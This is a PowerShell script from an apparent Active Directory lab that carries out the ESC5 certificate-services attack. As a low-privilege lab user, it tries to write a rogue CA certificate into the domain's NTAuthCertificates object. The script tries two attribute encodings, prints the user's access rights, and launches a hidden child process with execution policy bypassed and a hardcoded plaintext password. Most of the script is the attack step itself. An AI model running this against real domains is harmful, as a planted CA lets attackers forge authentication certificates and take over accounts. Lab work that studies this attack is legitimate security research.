<#
W3B-11-dc01-bob-ntauth.ps1
Wave 3 block 2: ESC5 sub-case A, the write itself, as LAB\bob.

The Linux attempt (lab/w3/esc5a-ntauth.sh) failed with
`ldap_modify: Insufficient access (50)`, so this script repeats the write from
Windows with Set-ADObject as bob, prints the ACE that is supposed to allow it,
and reports the exact error. It also tries the two attribute encodings
(byte[] add vs -Replace of the whole multi-valued attribute) so a client-side
encoding problem is distinguishable from a real ACL denial.

Runs on DC01 as the local Administrator; everything AD-related runs as bob.
#>

param(
    [string]$Mac,
    [string]$UserName = 'LAB\bob',
    [string]$Password = 'P@ssw0rd-bob',
    [string]$DerPath = 'C:\lab\rogue.der'
)

$ErrorActionPreference = 'Continue'
$log = 'C:\lab\export\esc5\bob-ntauth-write.txt'
New-Item -ItemType Directory -Force -Path 'C:\lab\export\esc5' | Out-Null
$cred = New-Object System.Management.Automation.PSCredential(
    $UserName, (ConvertTo-SecureString $Password -AsPlainText -Force))

$body = @'
$ErrorActionPreference = 'Continue'
Import-Module ActiveDirectory
$cfg = (Get-ADRootDSE).configurationNamingContext
$dn = "CN=NTAuthCertificates,CN=Public Key Services,CN=Services,$cfg"
"identity: $([System.Security.Principal.WindowsIdentity]::GetCurrent().Name)"
$der = [IO.File]::ReadAllBytes('C:\lab\rogue.der')
"rogue DER bytes: $($der.Length)"
$o = Get-ADObject -Identity $dn -Properties cACertificate
"cACertificate count before: $(@($o.cACertificate).Count)"

$acl = (Get-ADObject -Identity $dn -Properties nTSecurityDescriptor).nTSecurityDescriptor
"--- my effective ACEs on the object ---"
$sid = [System.Security.Principal.WindowsIdentity]::GetCurrent().User.Value
$acl.Access | Where-Object { $_.IdentityReference.Value -eq $sid } | ForEach-Object {
    "  {0} rights=0x{1:X8} obj={2} inherited={3}" -f $_.AccessControlType, [int]$_.ActiveDirectoryRights, $_.ObjectType, $_.IsInherited
}

"--- attempt 1: Set-ADObject -Add cACertificate (byte[]) ---"
try {
    Set-ADObject -Identity $dn -Add @{ cACertificate = $der } -ErrorAction Stop
    'ATTEMPT1: SUCCESS'
} catch {
    "ATTEMPT1 FAILED: $($_.Exception.Message)"
}

"--- attempt 2: set the whole attribute (existing + new) ---"
try {
    $all = @($o.cACertificate) + @(,$der)
    Set-ADObject -Identity $dn -Replace @{ cACertificate = $all } -ErrorAction Stop
    'ATTEMPT2: SUCCESS'
} catch {
    "ATTEMPT2 FAILED: $($_.Exception.Message)"
}

$o2 = Get-ADObject -Identity $dn -Properties cACertificate
"cACertificate count after: $(@($o2.cACertificate).Count)"
'@

Set-Content -Path 'C:\lab\w3b-bob-ntauth.ps1' -Value $body -Encoding ASCII
Remove-Item $log -ErrorAction SilentlyContinue
$p = Start-Process -FilePath 'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe' `
    -Credential $cred -LoadUserProfile -WindowStyle Hidden -PassThru -Wait `
    -RedirectStandardOutput $log -RedirectStandardError 'C:\lab\export\esc5\bob-ntauth-write.err.txt' `
    -ArgumentList @('-NoProfile','-NonInteractive','-ExecutionPolicy','Bypass','-File','C:\lab\w3b-bob-ntauth.ps1')
Get-Content $log | ForEach-Object { Write-Host $_ }
Write-Host "bob child exit=$($p.ExitCode)"
Write-Host 'RESULT: BOB_NTAUTH_DONE'
